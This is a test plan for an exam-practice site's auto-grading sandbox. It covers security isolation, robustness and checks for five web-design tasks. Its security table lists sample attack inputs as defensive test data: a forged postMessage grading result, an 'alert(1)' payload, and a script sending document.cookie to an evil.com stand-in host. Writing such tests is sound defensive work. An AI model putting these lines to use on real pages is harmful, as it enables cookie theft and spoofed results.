# CTK-CORE-01｜INT-009-A 術科沙盒自動評測測試驗證計畫書
## Practical Sandbox Evaluation Test Plan (R2 Final Audit)

**任務代號：** `CTK-CORE-01-INT-009-A-TEST-PLAN`  
**所屬批次：** `INT-009` (術科沙盒自動評測與 DOM 檢驗規格設計)  
**修訂版本：** `R2` (最終規格正確性核對與測資錯置修正)  
**設計日期：** 2026-11-29  
**計畫目標：** 為未來 INT-009-B 實作提供 19 大具備精確預期結果與真實官方題組對齊之驗收測試案例。

---

## 一、測試案例全集 (19 大整合測試矩陣)

### 1. 安全隔離與通訊防禦類測試 (Security & Isolation)

| 編號 | 測試案例名稱 | 測試情境說明 | 模擬攻擊 / 輸入特徵 | 預期判定與防禦行為 | 驗收標準 (Assertion) |
|:---:|:---|:---|:---|:---:|:---|
| **TC-SEC-01** | **偽造 postMessage 來源** | 外部惡意腳本或未受控視窗向父頁面發送偽造評測完成訊息 | `window.postMessage({ type: 'EVALUATION_RESULT_REPORT', verdict: 'ALL_PASSED' }, '*')` | **直接拒絕並忽略** | `event.source !== sandbox.contentWindow`，系統不更新任何狀態，維持原進度 |
| **TC-SEC-02** | **格式錯誤 Payload 防護** | 沙盒回傳損毀、缺少必填欄位或惡意代碼字串之 Payload | `{ type: 'EVALUATION_RESULT_REPORT', payload: null, eval: 'alert(1)' }` | **安全攔截並丟棄** | 嚴格 Schema 驗證未過，主應用無未捕獲例外，安全維持原狀態 |
| **TC-SEC-03** | **過期 evaluationRunId 防護** | 前一次已逾時或已結案之評測殘留訊息延遲抵達 | 訊息中 `evaluationRunId` 與當前正在執行的 `currentRunId` 不符 | **直接丟棄** | 忽略過期事件，不覆蓋當前評測生命週期狀態 |
| **TC-SEC-04** | **逾時後資源徹底清理** | 觸發 3000ms 逾時看門狗後，查核沙盒與記憶體殘留 | 沙盒執行死迴圈導致 3 秒逾時 | **銷毀節點與清理** | 1. `iframe` 從 DOM 徹底移除<br>2. `revokeObjectURL` 被呼叫<br>3. `removeEventListener` 被呼叫<br>4. 計時器被 `clearTimeout` |
| **TC-SEC-05** | **跨站外洩阻絕 (CSP)** | 學生代碼嘗試透過 Fetch 或 Image 向外洩漏資料 | `<script>fetch('https://evil.com/leak?c=' + document.cookie)</script>` | **瀏覽器網路層阻斷** | CSP `connect-src 'none'` 直接阻絕連線，沙盒來源為 `null`，無法取得主應用 Cookies |

---

### 2. 評測強韌性與邊界流轉類測試 (Robustness & State Transitions)

| 編號 | 測試案例名稱 | 測試情境說明 | 輸入或觸發條件 | 預期流程狀態與判定 | 驗收標準 (Assertion) |
|:---:|:---|:---|:---|:---:|:---|
| **TC-ROB-01** | **重複提交限流 (Throttle)** | 學生在評測執行中連續狂點「提交評測」按鈕 | 處於 `EVALUATING` 狀態時再次觸發點擊 | **維持單次執行** | 觸發 Debounce/Throttle 阻斷，不重複派發沙盒，不中斷正在執行的評測 |
| **TC-ROB-02** | **超過重試上限防護** | 連續發生沙盒載入失敗或逾時異常 | 連續重試達到 2 次上限（累計 3 次） | `executionStatus: 'ABORTED'`<br>`verdict: 'EVALUATION_ERROR'` | 停止自動重試，鎖定重試按鈕，提示學生檢查代碼是否有死迴圈 |
| **TC-ROB-03** | **評測中編輯代碼快照防護** | 點擊評測後，學生立即在 Monaco 沙盒輸入新代碼 | 代碼處於評測執行管道中，前端檔案樹發生變更 | **快照不可變性** | 評測引擎檢驗的是點擊當下的快照字串，編輯中的代碼不影響本輪結果 |
| **TC-ROB-04** | **版本不一致隔離** | 題組 Version A 與 Version B 測試規則互相獨立 | 切換至 Version B 執行評測，但載入 Version A 答案 | **準確抓出版本不符** | 正確套用 Version B 專屬測資規則，不發生跨版本規則污染 |
| **TC-ROB-05** | **系統錯誤隔離 (不扣分)** | 沙盒環境超時或瀏覽器核心限制崩潰 | 評測中途觸發沙盒逾時 (>3000ms) | `executionStatus: 'ABORTED'`<br>`verdict: 'EVALUATION_ERROR'` | 判定絕非 `FAILED`，學生現存分數與步驟完成進度保持完好，不予扣分 |
| **TC-ROB-06** | **使用者主動取消** | 評測執行中學生點擊「取消」按鈕 | 處於 `EVALUATING` 點擊取消 | `executionStatus: 'ABORTED'`<br>`verdict: 'USER_CANCELLED'` | 流程安全中止，沙盒銷毀，**不判定為系統錯誤，不扣分** |
| **TC-ROB-07** | **資料嚴重不足 (空檔案)** | 學生僅輸入空白或僅有 `<html/>` 標籤即點擊評測 | 程式碼長度 < 20 字元或無有效標籤 | `executionStatus: 'COMPLETED'`<br>`verdict: 'INSUFFICIENT_DATA'` | 不給予 0 分侮辱性回饋，友善引導填寫基本 HTML 骨架 |

---

### 3. 五大官方術科題組真實考點專屬測試 (Task 1~5 Dedicated Test Cases)

> [!NOTE]
> **R2 關鍵修正**：以下案例已完全對齊 `backend/prisma/seed-practical-tasks.ts` 與 `frontend/src/data/practicalTasksData.ts` 原始題組資產，徹底消除 R1 中錯置的音訊、題名與排版特徵。

| 編號 | 題組對象與官方代碼 | 核心檢核考點 | 輸入代碼特徵 | 預期判定 (Verdict) | 專屬檢核點與斷言 |
|:---:|:---|:---|:---|:---:|:---|
| **TC-TASK-01** | **Task 1 (104301)**<br>校園社團介紹網 | Iframe 佈局、選單 target 綁定與 1024px 水平居中 | 包含 `.layout-container` 1024px 居中、跑馬燈全文字匹配、`iframe[name="content"]`、選單 `target="content"`、回首頁 `target="_top"` | **`ALL_PASSED`** | 1. 斷言 `doc.querySelector('iframe[name="content"]')` 存在<br>2. 斷言選單 `a` 標籤 `getAttribute('target') === 'content'`<br>3. 斷言回首頁連結 `target="_top"`<br>4. 斷言版面置中樣式 |
| **TC-TASK-02** | **Task 2 (104302)**<br>運動廣場連結網<br>*(R2 修正題名與特性)* | 橫幅文字陰影、7 大選單、訪客留言表單單選鈕群組 | 包含 header `text-shadow: 10px 10px 15px #333333`、7 大選單連結、訪客留言表單單選鈕 `name="gender"` 同名、reset 按鈕 | **`ALL_PASSED`** | 1. 斷言 header 標題文字具有指定 `text-shadow`<br>2. 斷言 7 大選單超連結存在且無死鏈<br>3. 斷言性別單選鈕 `radio` 為相同 `name` 群組<br>4. 斷言表單具備 `type="reset"` 重設按鈕 |
| **TC-TASK-03** | **Task 3 (104303)**<br>國家公園介紹網<br>*(R2 修正題名與特性)* | 7 列 1 欄選單表格、影像地圖 (Image Map)、park.mp3 下載 | 包含 7 列 1 欄 `table` 選單、跑馬燈文字完全匹配、`<map name="...">`、`<area shape="rect">`、`<area shape="poly">`、`<a href="park.mp3" download>` | **`ALL_PASSED`** | 1. 斷言左側選單為 7 列 1 欄表格結構<br>2. 斷言跑馬燈文字無錯別字<br>3. 斷言 `map` 內含 `shape="rect"` 與 `shape="poly"` 區域<br>4. 斷言檔案下載標籤包含 `download` 屬性 |
| **TC-TASK-04** | **Task 4 (104304)**<br>網路行銷購物網<br>*(R2 修正題名與特性)* | 3×3 表格圖文展示、背景音樂自動循環、皮件新視窗超連結 | 包含 3×3 表格 (列高 150px, 欄寬 200/300/300px)、`<audio src="music/0401.mp3" autoplay loop>`、真皮皮包/短夾超連結 `target="_blank"` | **`ALL_PASSED`** | 1. 斷言 3×3 表格標籤與行列尺寸樣式<br>2. 斷言 `<audio>` 具備 `autoplay` 與 `loop` 屬性<br>3. 斷言皮件超連結 `getAttribute('target') === '_blank'`<br>4. 斷言購買確認單選鈕群組存在 |
| **TC-TASK-05** | **Task 5 (104305)**<br>書曼的旅遊相簿<br>*(R2 修正題名與特性)* | 頂端跑馬燈、背景音樂、左側 12×1 表格選單、相簿縮圖游標樣式 | 包含 1024×50 跑馬燈、`<audio src="music/0501.mp3" autoplay loop>`、左側 12×1 選單、相簿縮圖 `cursor: pointer` 與邊框 `#00FFFF` | **`ALL_PASSED`** | 1. 斷言頂端跑馬燈文字完全匹配<br>2. 斷言 `<audio>` 具備 `autoplay` 與 `loop`<br>3. 斷言左側為 12×1 表格選單結構<br>4. 斷言相簿縮圖計算樣式包含 `cursor: pointer` |
| **TC-TASK-06** | **人工審查狀態獨立性** | 自動測資全過，但含有 Photoshop/影像合成步驟 | 學生通過 Task 1 全部自動測資 | **`ALL_PASSED` (自動)**<br>+ **`PENDING_REVIEW` (人工)** | **斷言 UI 不得呈現綠色打勾！** 僅呈現藍色「代碼通過 · 待人工核驗」徽章 |
| **TC-TASK-07** | **部分通過扣分診斷** | 題組一結構正確，但跑馬燈缺漏 2 個字 | 版面居中且 iframe 正確，但 marquee 少字 | **`PARTIALLY_PASSED`** | 得分 85 分，扣分建議清晰明確指出缺漏文字，引導學生修改 |

---

## 二、測試執行機制與斷言工具設計

在未來 INT-009-B 實作時，測試套件將依循以下規範分層執行：
1. **單元測試 (`backend/src/modules/practical/tests/` & `frontend/src/tests/practical/`)**：
   - 採用 Vitest 配合 JSDOM 執行純邏輯檢驗（Regex 規則匹配、TestCase 分數聚合、三維狀態機轉移合法性、解耦欄位校驗）。
2. **端對端實機沙盒驗證 (`tests/practical-sandbox-cdp.test.ts`)**：
   - 透過 Chrome CDP 載入實際 Iframe 沙盒，模擬真實 postMessage 來源偽造攻擊、3 秒逾時強制中斷、資源銷毀確認與 CSP 網路阻斷斷言。
